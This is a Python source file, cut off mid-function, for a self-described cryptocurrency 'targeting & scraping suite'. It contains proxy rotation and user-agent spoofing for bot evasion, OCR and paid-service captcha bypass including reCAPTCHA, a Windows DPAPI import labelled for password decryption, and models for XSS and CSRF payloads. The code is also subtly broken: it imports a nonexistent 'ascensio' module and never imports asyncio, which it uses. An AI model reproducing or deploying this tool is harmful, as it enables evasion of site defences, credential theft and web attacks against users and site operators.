
"""
ENHANCED CRYPTO MASTER TOOL - With Browser Popup Integration
Ultimate Cryptocurrency Targeting & Scraping Suite with automatic browser popup for better results
"""
import ascensio
import csv
import aiohttp
import json
import re
import os
import argparse
import random
from datetime import datetime
import aiohttp
from urllib.parse import urljoin, urlparse, parse_qs, quote
from bs4 import BeautifulSoup
import concurrent.futures
from playwright.async_api import async_playwright
import sqlite3
import hashlib
import base64
import subprocess
import webbrowser
import time
import requests
import psutil
import sys
import ctypes
import logging
import threading
import shutil
from typing import Dict, List, Optional, Tuple, Set, Any, Union
from dataclasses import dataclass
from pathlib import Path
import binascii

# Web3 imports for blockchain interaction
try:
    from web3 import Web3
    WEB3_AVAILABLE = True
except ImportError:
    WEB3_AVAILABLE = False
    print("[!] web3 not available. Install with: pip install web3")

# Windows DPAPI for password decryption
try:
    import win32crypt
    WIN32CRYPT_AVAILABLE = True
except ImportError:
    WIN32CRYPT_AVAILABLE = False
    print("[!] pywin32 not available. Install with: pip install pywin32")

# Optional imports with fallbacks
try:
    import lxml.html
    import lxml.etree
    LXML_AVAILABLE = True
except ImportError:
    LXML_AVAILABLE = False
    print("[!] lxml not available. Install with: pip install lxml")

try:
    from pydantic import BaseModel , Field, field_validator, model_validator
    PYDANTIC_AVAILABLE = True
except ImportError:
    PYDANTIC_AVAILABLE = False
    print("[!] pydantic not available. Install with: pip install pydantic>=2.0.0")
    # Create fallback classes
    class BaseModel:
        def __init__(self, **kwargs):
            for key, value in kwargs.items():
                setattr(self, key, value)
        def model_dump(self):
            return self.__dict__
        # For backward compatibility
        def dict(self):
            return self.__dict__
    Field = lambda *args, **kwargs: None
    def field_validator(*args, **kwargs):
        def decorator(func):
            return func
        return decorator
    def model_validator(*args, **kwargs):
        def decorator(func):
            return func
        return decorator

try:
    from fake_useragent import UserAgent
    FAKE_UA_AVAILABLE = True
except ImportError:
    FAKE_UA_AVAILABLE = False
    print("[!] fake-useragent not available. Install with: pip install fake-useragent")
    # Create fallback class
    class UserAgent:
        def __init__(self):
            pass
        def __getitem__(self, browser):
            return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36"

try:
    from colorama import Fore, Style, init as colorama_init
    colorama_init(autoreset=True)
    COLORAMA_AVAILABLE = True
except ImportError:
    COLORAMA_AVAILABLE = False
    # Create fallback classes
    class _NoColor:
        def __getattr__(self, name):
            return ''
    Fore = Style = _NoColor()
    print("[!] colorama not available. Install with: pip install colorama")

try:
    from io import BytesIO
    from PIL import Image
    import tempfile
    import cv2
    import numpy as np
    import pytesseract
    CAPTCHA_OCR_AVAILABLE = True
except ImportError:
    CAPTCHA_OCR_AVAILABLE = False
    print("[!] Captcha OCR dependencies not available. Install with: pip install Pillow opencv-python pytesseract")

try:
    from anticaptchaofficial import imagecaptcha, recaptchav2, recaptchav3
    ANTICAPTCHA_AVAILABLE = True
except ImportError:
    ANTICAPTCHA_AVAILABLE = False
    print("[!] anticaptchaofficial not available. Install with: pip install anticaptchaofficial")

class ProxyManager:
    """Advanced proxy rotation and management system for bot evasion"""

    # Default proxy list to use when no custom proxies are provided
    DEFAULT_PROXIES = [
        "51.159.115.233:3128",
        "165.225.116.89:10605",
        "165.225.116.94:10605",
        "165.225.116.92:10605",
        "165.225.116.91:10605",
        "165.225.116.90:10605",
        "165.225.116.93:10605",
        "165.225.116.95:10605",
        "45.8.106.59:80",
        "45.8.107.73:80"
    ]

    def __init__(self, proxy_list: List[str] = None, auto_proxy: bool = True, 
                 proxy_test_url: str = "https://httpbin.org/ip", 
                 max_requests_per_proxy: int = 10,
                 proxy_timeout: int = 5, skip_proxy_test: bool = False):
        """
        Initialize the proxy manager
        
        Args:
            proxy_list: List of proxies to use
            auto_proxy: Whether to use default proxies if no custom proxies provided
            proxy_test_url: URL to test proxies against
            max_requests_per_proxy: Maximum requests per proxy before rotation
            proxy_timeout: Timeout for proxy testing in seconds
        """
        # Use provided proxies, default proxies, or both
        if proxy_list and auto_proxy:
            self.proxy_list = proxy_list + self.DEFAULT_PROXIES
        elif proxy_list:
            self.proxy_list = proxy_list
        elif auto_proxy:
            self.proxy_list = self.DEFAULT_PROXIES
        else:
            self.proxy_list = []
            
        # Initialize proxy state tracking
        self.current_proxy_index = 0
        self.failed_proxies = set()
        self.working_proxies = []
        self.proxy_performance = {}  # Track response times
        self.request_count = 0
        self.max_requests_per_proxy = max_requests_per_proxy
        self.proxy_timeout = proxy_timeout
        self.proxy_test_url = proxy_test_url
        self.last_ip = None
        self.proxy_lock = threading.Lock()
        self.async_proxy_lock = asyncio.Lock()
        
        # Set up logging
        self.logger = logging.getLogger("ProxyManager")
        self.logger.setLevel(logging.INFO)
        
        if self.proxy_list and skip_proxy_test:
            print("[*] Skipping proxy testing - using all proxies without testing")
            self.working_proxies = self.proxy_list.copy()

    async def test_all_proxies_async(self):
        """Asynchronously test all proxies and keep only working ones."""
        print(f"[*] Testing {len(self.proxy_list)} proxies (timeout: {self.proxy_timeout}s each)...")
        working_proxies = []
        failed_proxies = set()

        async def test_single_proxy(session, proxy):
            try:
                start_time = time.time()
                # aiohttp uses proxy URL directly
                proxy_url = self.parse_proxy(proxy)['http']
                # Use shorter timeout per proxy to prevent hanging
                timeout = aiohttp.ClientTimeout(total=5)
                async with session.get(self.proxy_test_url, proxy=proxy_url, timeout=timeout) as response:
                    elapsed = time.time() - start_time
                    if response.status == 200:
                        return proxy, elapsed, None
                    else:
                        return proxy, None, f"HTTP {response.status}"
            except Exception as e:
                return proxy, None, str(e)

        try:
            async with aiohttp.ClientSession() as session:
                # Create tasks with individual timeouts
                tasks = [asyncio.wait_for(test_single_proxy(session, proxy), timeout=10) 
                        for proxy in self.proxy_list]
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                for res in results:
                    if isinstance(res, Exception):
                        continue
                    try:
                        proxy, elapsed, error = res
                        if elapsed is not None:
                            working_proxies.append(proxy)
                            self.proxy_performance[proxy] = elapsed
                        else:
                            failed_proxies.add(proxy)
                    except Exception:
                        pass  # Skip malformed results

            async with self.async_proxy_lock:
                self.working_proxies = working_proxies
                self.failed_proxies = failed_proxies
                print(f"[+] Found {len(self.working_proxies)} working proxies.")
        except Exception as e:
            print(f"[!] Proxy testing encountered an error: {e}")
            # Use all proxies as working if testing fails
            async with self.async_proxy_lock:
                self.working_proxies = self.proxy_list.copy()
                self.failed_proxies = set()

    def get_next_proxy(self) -> Optional[Dict[str, str]]:
        """Get next working proxy with smart rotation"""
        with self.proxy_lock:
            if not self.proxy_list:
                return None
                
            # If we've tested proxies and have working ones, use those
            proxy_pool = self.working_proxies if self.working_proxies else self.proxy_list
            
            # Filter out failed proxies
            available_proxies = [p for p in proxy_pool if p not in self.failed_proxies]
            
            # If no available proxies, retry failed ones or return None
            if not available_proxies:
                if len(self.failed_proxies) > 0:
                    # Reset some failed proxies to try again
                    self.failed_proxies = set(list(self.failed_proxies)[len(self.failed_proxies)//2:])
                    available_proxies = [p for p in proxy_pool if p not in self.failed_proxies]
                    if not available_proxies:
                        return None
                else:
                    return None
            
            # Select next proxy using different strategies
            selection_strategy = random.choice(['sequential', 'random', 'performance'])
            
            if selection_strategy == 'sequential':
                # Sequential rotation
                proxy = available_proxies[self.current_proxy_index % len(available_proxies)]
                self.current_proxy_index = (self.current_proxy_index + 1) % len(available_proxies)
            elif selection_strategy == 'random':
                # Random selection
                proxy = random.choice(available_proxies)
            else:
                # Performance-based selection (prefer faster proxies)
                if self.proxy_performance:
                    # Sort by response time and take one of the top 3
                    sorted_proxies = sorted(
                        [p for p in available_proxies if p in self.proxy_performance],
                        key=lambda x: self.proxy_performance[x]
                    )
                    if sorted_proxies:
                        proxy = sorted_proxies[0] if len(sorted_proxies) == 1 else random.choice(sorted_proxies[:min(3, len(sorted_proxies))])
                    else:
                        proxy = random.choice(available_proxies)
                else:
                    proxy = random.choice(available_proxies)
            
            self.request_count += 1
            
            # Reset failed proxies periodically
            if self.request_count % 50 == 0:
                self.failed_proxies.clear()
                
            # Format the proxy for use with requests
            return self.parse_proxy(proxy)

    def parse_proxy(self, proxy_str: str) -> Dict[str, str]:
        """Parse proxy string into requests format"""
        if '://' not in proxy_str:
            proxy_str = f'http://{proxy_str}'

        parsed = urlparse(proxy_str)
        return {
            'http': proxy_str,
            'https': proxy_str.replace('http://', 'https://') if proxy_str.startswith('http://') else proxy_str
        }

    def mark_proxy_failed(self, proxy: str):
        """Mark proxy as failed"""
        with self.proxy_lock:
            # Extract proxy address from dictionary if needed
            if isinstance(proxy, dict):
                for protocol, proxy_str in proxy.items():
                    if protocol in ['http', 'https']:
                        proxy = proxy_str
                        break
                        
            # Remove protocol prefix if present
            for prefix in ['http://', 'https://', 'socks5://']:
                if proxy.startswith(prefix):
                    proxy = proxy[len(prefix):]
                    break
                    
            self.failed_proxies.add(proxy)
            if proxy in self.working_proxies:
                self.working_proxies.remove(proxy)
            print(f"[-] Marked proxy {proxy} as failed")

class UserAgentManager:
    """Advanced user agent management for bot evasion"""
    
    # Common user agents for different browsers and devices
    COMMON_USER_AGENTS = {
        "chrome_win": [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36"
        ],
        "chrome_mac": [
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36"
        ],
        "firefox_win": [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/118.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/117.0"
        ],
        "firefox_mac": [
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/118.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/117.0"
        ],
        "safari": [
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15"
        ],
        "edge": [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36 Edg/118.0.2088.46",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36 Edg/117.0.2045.47"
        ],
        "mobile_android": [
            "Mozilla/5.0 (Linux; Android 13; SM-S901B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 13; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36"
        ],
        "mobile_ios": [
            "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1"
        ]
    }
    
    def __init__(self, use_fake_ua=True, custom_ua_list=None, browser_type=None):
        """
        Initialize the user agent manager
        
        Args:
            use_fake_ua: Whether to use fake-useragent library
            custom_ua_list: Custom list of user agents to use
            browser_type: Specific browser type to use from COMMON_USER_AGENTS
        """
        self.use_fake_ua = use_fake_ua
        self.custom_ua_list = custom_ua_list or []
        self.browser_type = browser_type
        
        # Lazy-initialize fake-useragent to avoid hanging during __init__
        self.fake_ua = None
        self._fake_ua_initialized = False
        if not FAKE_UA_AVAILABLE:
            print("[-] fake-useragent library not available. Using fallback list.")
            self.use_fake_ua = False
        
        # Build user agent pool (this is fast and doesn't require network)
        self.ua_pool = self._build_ua_pool()
        
        # Track user agent usage
        self.ua_usage_count = {}
        self.last_ua = None
        self.ua_lock = threading.Lock()
    
    def _lazy_init_fake_ua(self):
        """Lazily initialize fake-useragent only when needed (non-blocking)"""
        if self._fake_ua_initialized:
            return
        
        if self.use_fake_ua and FAKE_UA_AVAILABLE and not self.fake_ua:
            try:
                # Initialize with a very short timeout to prevent hanging
                import concurrent.futures
                
                def init_ua():
                    try:
                        return UserAgent(fallback="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36")
                    except Exception:
                        return None
                
                # Try to initialize with a 2-second timeout
                with concurrent.futures.ThreadPoolExecutor(max_workers=1) as executor:
                    future = executor.submit(init_ua)
                    try:
                        self.fake_ua = future.result(timeout=2)
                        if self.fake_ua:
                            self._fake_ua_initialized = True
                    except concurrent.futures.TimeoutError:
                        print("[-] fake-useragent initialization timed out. Using fallback.")
                        self.use_fake_ua = False
                    except Exception as e:
                        print(f"[-] Failed to initialize fake-useragent: {e}. Using fallback.")
                        self.use_fake_ua = False
            except Exception as e:
                print(f"[-] Error initializing fake-useragent: {e}")
                self.use_fake_ua = False
    
    def _build_ua_pool(self):
        """Build a pool of user agents based on configuration"""
        ua_pool = []
        
        # Add custom user agents if provided
        if self.custom_ua_list:
            ua_pool.extend(self.custom_ua_list)
        
        # Add browser-specific user agents if specified
        if self.browser_type and self.browser_type in self.COMMON_USER_AGENTS:
            ua_pool.extend(self.COMMON_USER_AGENTS[self.browser_type])
        # Otherwise add all common user agents
        elif not self.browser_type:
            for browser_uas in self.COMMON_USER_AGENTS.values():
                ua_pool.extend(browser_uas)
        
        return ua_pool
    
    def get_random_ua(self):
        """Get a random user agent"""
        with self.ua_lock:
            # Try fake-useragent first if enabled (lazy initialization)
            if self.use_fake_ua:
                try:
                    self._lazy_init_fake_ua()
                    if self.fake_ua:
                        browser_types = ['chrome', 'firefox', 'safari', 'edge']
                        browser = random.choice(browser_types)
                        return self.fake_ua[browser]
                except Exception:
                    pass
            
            # Fall back to our pool if fake-useragent fails or is disabled
            if self.ua_pool:
                return random.choice(self.ua_pool)
            
            # Default fallback
            return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36"
    
    def get_consistent_ua(self, session_id=None):
        """Get a consistent user agent for a session"""
        with self.ua_lock:
            # If no session ID, use a random one
            if not session_id:
                session_id = random.randint(1, 1000)
            
            # Use session ID to consistently select a user agent (lazy initialization)
            if self.use_fake_ua:
                try:
                    self._lazy_init_fake_ua()
                    if self.fake_ua:
                        # Use session ID to determine browser type
                        browser_types = ['chrome', 'firefox', 'safari', 'edge']
                        browser_index = session_id % len(browser_types)
                        browser = browser_types[browser_index]
                        return self.fake_ua[browser]
                except Exception:
                    pass
            
            # Fall back to our pool
            if self.ua_pool:
                index = session_id % len(self.ua_pool)
                return self.ua_pool[index]
            
            # Default fallback
            return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36"
    
    def get_next_ua(self, rotate=True):
        """Get the next user agent with rotation strategy"""
        with self.ua_lock:
            # Strategy 1: Use least used UA
            if rotate and self.ua_usage_count:
                least_used = min(self.ua_usage_count.items(), key=lambda x: x[1])
                least_used_ua = least_used[0]
                self.ua_usage_count[least_used_ua] += 1
                self.last_ua = least_used_ua
                return least_used_ua
            
            # Strategy 2: Random UA
            ua = self.get_random_ua()
            
            # Track usage
            if ua not in self.ua_usage_count:
                self.ua_usage_count[ua] = 0
            self.ua_usage_count[ua] += 1
            self.last_ua = ua
            
            return ua
    
    def get_headers(self, additional_headers=None, skip_fake_ua=False):
        """Get complete headers with user agent and optional additional headers"""
        # Always use built-in pool to prevent hangs (never lazy-init fake_ua during runtime)
        # fake_ua can be initialized later if really needed, but not during critical operations
        with self.ua_lock:
            if self.ua_pool:
                ua = random.choice(self.ua_pool)
            else:
                ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36"
        
        headers = {
            "User-Agent": ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-User": "?1",
            "DNT": "1"
        }
        
        if additional_headers:
            headers.update(additional_headers)
            
        return headers

class CaptchaSolver:
    """Captcha solving integration for bypassing anti-bot protections"""
    
    def __init__(self, api_key=None, solver_type="ai", tesseract_path=None):
        """
        Initialize the captcha solver
        
        Args:
            api_key: API key for 2captcha or similar service
            solver_type: Type of solver to use ('ai', '2captcha', or 'tesseract')
            tesseract_path: Path to tesseract executable for OCR
        """
        self.api_key = api_key
        self.solver_type = solver_type
        
        # Check if required dependencies are available
        if not CAPTCHA_OCR_AVAILABLE and solver_type in ['ai', 'tesseract']:
            print(f"[!] Warning: Captcha OCR dependencies not available. Captcha solving will be limited.")
            self.solver_type = None
        
        if not ANTICAPTCHA_AVAILABLE and solver_type == '2captcha':
            print(f"[!] Warning: anticaptchaofficial not available. 2captcha solving will not work.")
            self.solver_type = None
        
        # Set up tesseract for OCR-based solving if available
        if CAPTCHA_OCR_AVAILABLE and tesseract_path:
            pytesseract.pytesseract.tesseract_cmd = tesseract_path
        
        # Initialize 2captcha solver if API key is provided and library is available
        self.captcha_solver = None
        if api_key and solver_type == '2captcha' and ANTICAPTCHA_AVAILABLE:
            try:
                self.image_captcha_solver = imagecaptcha.ImageCaptcha()
                self.image_captcha_solver.set_key(api_key)
                
                self.recaptcha_v2_solver = recaptchav2.RecaptchaV2()
                self.recaptcha_v2_solver.set_key(api_key)
                
                self.recaptcha_v3_solver = recaptchav3.RecaptchaV3()
                self.recaptcha_v3_solver.set_key(api_key)
                
                print("[+] 2captcha solver initialized successfully")
            except Exception as e:
                print(f"[-] Failed to initialize 2captcha solver: {e}")
                self.solver_type = None
    
    async def solve_image_captcha(self, image_path=None, image_url=None, image_data=None):
        """Solve image-based captcha"""
        # Check if solver type is available
        if not self.solver_type:
            print("[!] No captcha solver available")
            return None

        loop = asyncio.get_running_loop()

        # 2captcha service
        if self.solver_type == '2captcha' and self.api_key and ANTICAPTCHA_AVAILABLE:
            try:
                if image_path:
                    result = await loop.run_in_executor(None, self.image_captcha_solver.solve_and_return_solution, image_path)
                elif image_url:
                    def solve_url():
                        return self.image_captcha_solver.solve_and_return_solution(url=image_url)
                    result = await loop.run_in_executor(None, solve_url)
                elif image_data:
                    def solve_data():
                        with tempfile.NamedTemporaryFile(suffix='.png', delete=False) as temp_file:
                            temp_file.write(image_data)
                            temp_path = temp_file.name
                        res = self.image_captcha_solver.solve_and_return_solution(temp_path)
                        os.remove(temp_path)
                        return res
                    result = await loop.run_in_executor(None, solve_data)
                else:
                    return None
                
                if result != 0:
                    print(f"[+] Captcha solved: {result}")
                    return result
                else:
                    print("[-] Failed to solve captcha with 2captcha")
                    return None
            except Exception as e:
                print(f"[-] Error solving captcha with 2captcha: {e}")
                return None
        
        # Tesseract OCR
        elif self.solver_type == 'tesseract' and CAPTCHA_OCR_AVAILABLE:
            try:
                img = None
                if image_path:
                    img = await loop.run_in_executor(None, cv2.imread, image_path)
                elif image_data:
                    nparr = np.frombuffer(image_data, np.uint8)
                    img = await loop.run_in_executor(None, cv2.imdecode, nparr, cv2.IMREAD_COLOR)
                elif image_url:
                    response = await loop.run_in_executor(None, requests.get, image_url)
                    nparr = np.frombuffer(response.content, np.uint8)
                    img = await loop.run_in_executor(None, cv2.imdecode, nparr, cv2.IMREAD_COLOR)
                else:
                    return None
                
                if img is None: return None

                def ocr_preprocess(image):
                    gray = cv2.cvtColor(image, cv2.COLOR_BGR2GRAY)
                    return cv2.threshold(gray, 0, 255, cv2.THRESH_BINARY_INV + cv2.THRESH_OTSU)[1]
                
                thresh = await loop.run_in_executor(None, ocr_preprocess, img)

                def do_ocr(image):
                    text = pytesseract.image_to_string(image, config='--psm 7')
                    return text.strip().replace(' ', '').replace('\n', '')

                text = await loop.run_in_executor(None, do_ocr, thresh)
                
                if text:
                    print(f"[+] Captcha solved with tesseract: {text}")
                    return text
                else:
                    print("[-] Failed to solve captcha with tesseract")
                    return None
            except Exception as e:
                print(f"[-] Error solving captcha with tesseract: {e}")
                return None
        
        # AI-based approach with OpenCV
        elif self.solver_type == 'ai' and CAPTCHA_OCR_AVAILABLE:
            try:
                img = None
                if image_path:
                    img = await loop.run_in_executor(None, cv2.imread, image_path)
                elif image_data:
                    nparr = np.frombuffer(image_data, np.uint8)
                    img = await loop.run_in_executor(None, cv2.imdecode, nparr, cv2.IMREAD_COLOR)
                elif image_url:
                    response = await loop.run_in_executor(None, requests.get, image_url)
                    nparr = np.frombuffer(response.content, np.uint8)
                    img = await loop.run_in_executor(None, cv2.imdecode, nparr, cv2.IMREAD_COLOR)
                else:
                    return None

                if img is None: return None

                def ai_preprocess(image):
                    gray = cv2.cvtColor(image, cv2.COLOR_BGR2GRAY)
                    blur = cv2.GaussianBlur(gray, (3, 3), 0)
                    thresh = cv2.adaptiveThreshold(blur, 255, cv2.ADAPTIVE_THRESH_GAUSSIAN_C, cv2.THRESH_BINARY_INV, 11, 2)
                    kernel = np.ones((1, 1), np.uint8)
                    opening = cv2.morphologyEx(thresh, cv2.MORPH_OPEN, kernel)
                    return cv2.GaussianBlur(opening, (1, 1), 0)

                result_img = await loop.run_in_executor(None, ai_preprocess, img)
                
                configs = [
                    '--psm 7 --oem 3 -c tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ',
                    '--psm 8 --oem 3 -c tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ',
                    '--psm 6 --oem 3 -c tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ'
                ]
                
                def do_ocr_multi(image, ocr_configs):
                    results = []
                    for config in ocr_configs:
                        text = pytesseract.image_to_string(image, config=config)
                        text = text.strip().replace(' ', '').replace('\n', '')
                        if text:
                            results.append(text)
                    return results

                results = await loop.run_in_executor(None, do_ocr_multi, result_img, configs)
                
                if results:
                    if len(results) > 1:
                        from collections import Counter
                        counter = Counter(results)
                        most_common = counter.most_common(1)[0][0]
                        print(f"[+] Captcha solved with AI approach: {most_common}")
                        return most_common
                    else:
                        print(f"[+] Captcha solved with AI approach: {results[0]}")
                        return results[0]
                else:
                    print("[-] Failed to solve captcha with AI approach")
                    return None
            except Exception as e:
                print(f"[-] Error solving captcha with AI approach: {e}")
                return None
        
        else:
            print(f"[!] Captcha solver type '{self.solver_type}' not available or missing dependencies")
            return None
    
    async def solve_recaptcha_v2(self, site_key, page_url):
        """Solve reCAPTCHA v2"""
        # Check if solver type is available
        if not self.solver_type:
            print("[!] No captcha solver available")
            return None
            
        if self.solver_type == '2captcha' and self.api_key and ANTICAPTCHA_AVAILABLE:
            try:
                loop = asyncio.get_running_loop()
                def do_solve():
                    self.recaptcha_v2_solver.set_website_url(page_url)
                    self.recaptcha_v2_solver.set_website_key(site_key)
                    return self.recaptcha_v2_solver.solve_and_return_solution()

                result = await loop.run_in_executor(None, do_solve)
                if result != 0:
                    print(f"[+] reCAPTCHA v2 solved")
                    return result
                else:
                    print("[-] Failed to solve reCAPTCHA v2")
                    return None
            except Exception as e:
                print(f"[-] Error solving reCAPTCHA v2: {e}")
                return None
        else:
            print(f"[!] reCAPTCHA v2 solving requires 2captcha service and API key")
            return None
    
    async def solve_recaptcha_v3(self, site_key, page_url, action="verify", min_score=0.7):
        """Solve reCAPTCHA v3"""
        # Check if solver type is available
        if not self.solver_type:
            print("[!] No captcha solver available")
            return None
            
        if self.solver_type == '2captcha' and self.api_key and ANTICAPTCHA_AVAILABLE:
            try:
                loop = asyncio.get_running_loop()
                def do_solve():
                    self.recaptcha_v3_solver.set_website_url(page_url)
                    self.recaptcha_v3_solver.set_website_key(site_key)
                    self.recaptcha_v3_solver.set_action(action)
                    self.recaptcha_v3_solver.set_min_score(min_score)
                    return self.recaptcha_v3_solver.solve_and_return_solution()

                result = await loop.run_in_executor(None, do_solve)
                if result != 0:
                    print(f"[+] reCAPTCHA v3 solved")
                    return result
                else:
                    print("[-] Failed to solve reCAPTCHA v3")
                    return None
            except Exception as e:
                print(f"[-] Error solving reCAPTCHA v3: {e}")
                return None
        else:
            print(f"[!] reCAPTCHA v3 solving requires 2captcha service and API key")
            return None
    
    async def detect_and_solve_captcha(self, html_content, page_url):
        """Detect and solve captcha from HTML content"""
        # Check if solver type is available
        if not self.solver_type:
            print("[!] No captcha solver available")
            return None
        
        # Advanced detection using both regex and DOM parsing
        captcha_detected = False
        captcha_solution = None
        
        # Use lxml for faster parsing if available
        if LXML_AVAILABLE:
            try:
                # Parse HTML with lxml
                dom = lxml.html.fromstring(html_content)
                
                # Check for reCAPTCHA v2 using XPath
                recaptcha_v2_elements = dom.xpath('//*[@data-sitekey]')
                if recaptcha_v2_elements:
                    site_key = recaptcha_v2_elements[0].get('data-sitekey')
                    if site_key:
                        print(f"[*] Detected reCAPTCHA v2 with site key: {site_key} (lxml)")
                        captcha_detected = True
                        captcha_solution = await self.solve_recaptcha_v2(site_key, page_url)
                
                # Check for image captcha using XPath
                if not captcha_detected:
                    img_captcha_elements = dom.xpath('//img[contains(@src, "captcha") or contains(@class, "captcha") or contains(@id, "captcha")]')
                    if img_captcha_elements:
                        img_url = img_captcha_elements[0].get('src')
                        if img_url:
                            if not img_url.startswith(('http://', 'https://')):
                                # Convert relative URL to absolute
                                base_url = urlparse(page_url)
                                img_url = f"{base_url.scheme}://{base_url.netloc}{img_url if img_url.startswith('/') else '/' + img_url}"
                            
                            print(f"[*] Detected image captcha at URL: {img_url} (lxml)")
                            captcha_detected = True
                            captcha_solution = await self.solve_image_captcha(image_url=img_url)
            except Exception as e:
                print(f"[!] Error using lxml for captcha detection: {e}")
        
        # Fall back to regex if lxml failed or captcha not detected
        if not captcha_detected:
            # Check for reCAPTCHA v2
            recaptcha_v2_pattern = r'data-sitekey="([^"]+)"'
            recaptcha_v2_match = re.search(recaptcha_v2_pattern, html_content)
            
            if recaptcha_v2_match:
                site_key = recaptcha_v2_match.group(1)
                print(f"[*] Detected reCAPTCHA v2 with site key: {site_key} (regex)")
                captcha_solution = await self.solve_recaptcha_v2(site_key, page_url)
            else:
                # Check for reCAPTCHA v3
                recaptcha_v3_pattern = r'grecaptcha\.execute\s*\(\s*[\'"]([^\'"]+)[\'"]'
                recaptcha_v3_match = re.search(recaptcha_v3_pattern, html_content)
                
                if recaptcha_v3_match:
                    site_key = recaptcha_v3_match.group(1)
                    print(f"[*] Detected reCAPTCHA v3 with site key: {site_key} (regex)")
                    captcha_solution = await self.solve_recaptcha_v3(site_key, page_url)
                else:
                    # Check for image captcha
                    img_captcha_pattern = r'<img[^>]+(?:captcha|CAPTCHA)[^>]+src="([^"]+)"'
                    img_captcha_match = re.search(img_captcha_pattern, html_content)
                    
                    if img_captcha_match:
                        img_url = img_captcha_match.group(1)
                        if not img_url.startswith(('http://', 'https://')):
                            # Convert relative URL to absolute
                            base_url = urlparse(page_url)
                            img_url = f"{base_url.scheme}://{base_url.netloc}{img_url if img_url.startswith('/') else '/' + img_url}"
                        
                        print(f"[*] Detected image captcha at URL: {img_url} (regex)")
                        captcha_solution = await self.solve_image_captcha(image_url=img_url)
        
        return captcha_solution

# Pydantic models for data validation
class XSSPayloadModel(BaseModel):
    """XSS payload validation model"""
    payload: str
    description: str
    type: str  # 'reflected', 'stored', 'dom'
    severity: str  # 'low', 'medium', 'high', 'critical'
    context: str  # 'html', 'attribute', 'script', 'url', 'style'
    
    @field_validator('type')
    @classmethod
    def validate_type(cls, v):
        if not v or not isinstance(v, str):
            return v
        allowed_types = ['reflected', 'stored', 'dom']
        if v.lower() not in allowed_types:
            raise ValueError(f"Type must be one of {allowed_types}")
        return v.lower()
    
    @field_validator('severity')
    @classmethod
    def validate_severity(cls, v):
        if not v or not isinstance(v, str):
            return v
        allowed_severities = ['low', 'medium', 'high', 'critical']
        if v.lower() not in allowed_severities:
            raise ValueError(f"Severity must be one of {allowed_severities}")
        return v.lower()
    
    @field_validator('context')
    @classmethod
    def validate_context(cls, v):
        if not v or not isinstance(v, str):
            return v
        allowed_contexts = ['html', 'attribute', 'script', 'url', 'style']
        if v.lower() not in allowed_contexts:
            raise ValueError(f"Context must be one of {allowed_contexts}")
        return v.lower()

class CSRFPayloadModel(BaseModel):
    """CSRF payload validation model"""
    payload: str
    description: str
    target_action: str
    severity: str
    
    @field_validator('severity')
    @classmethod
    def validate_severity(cls, v):
        if not v or not isinstance(v, str):
            return v
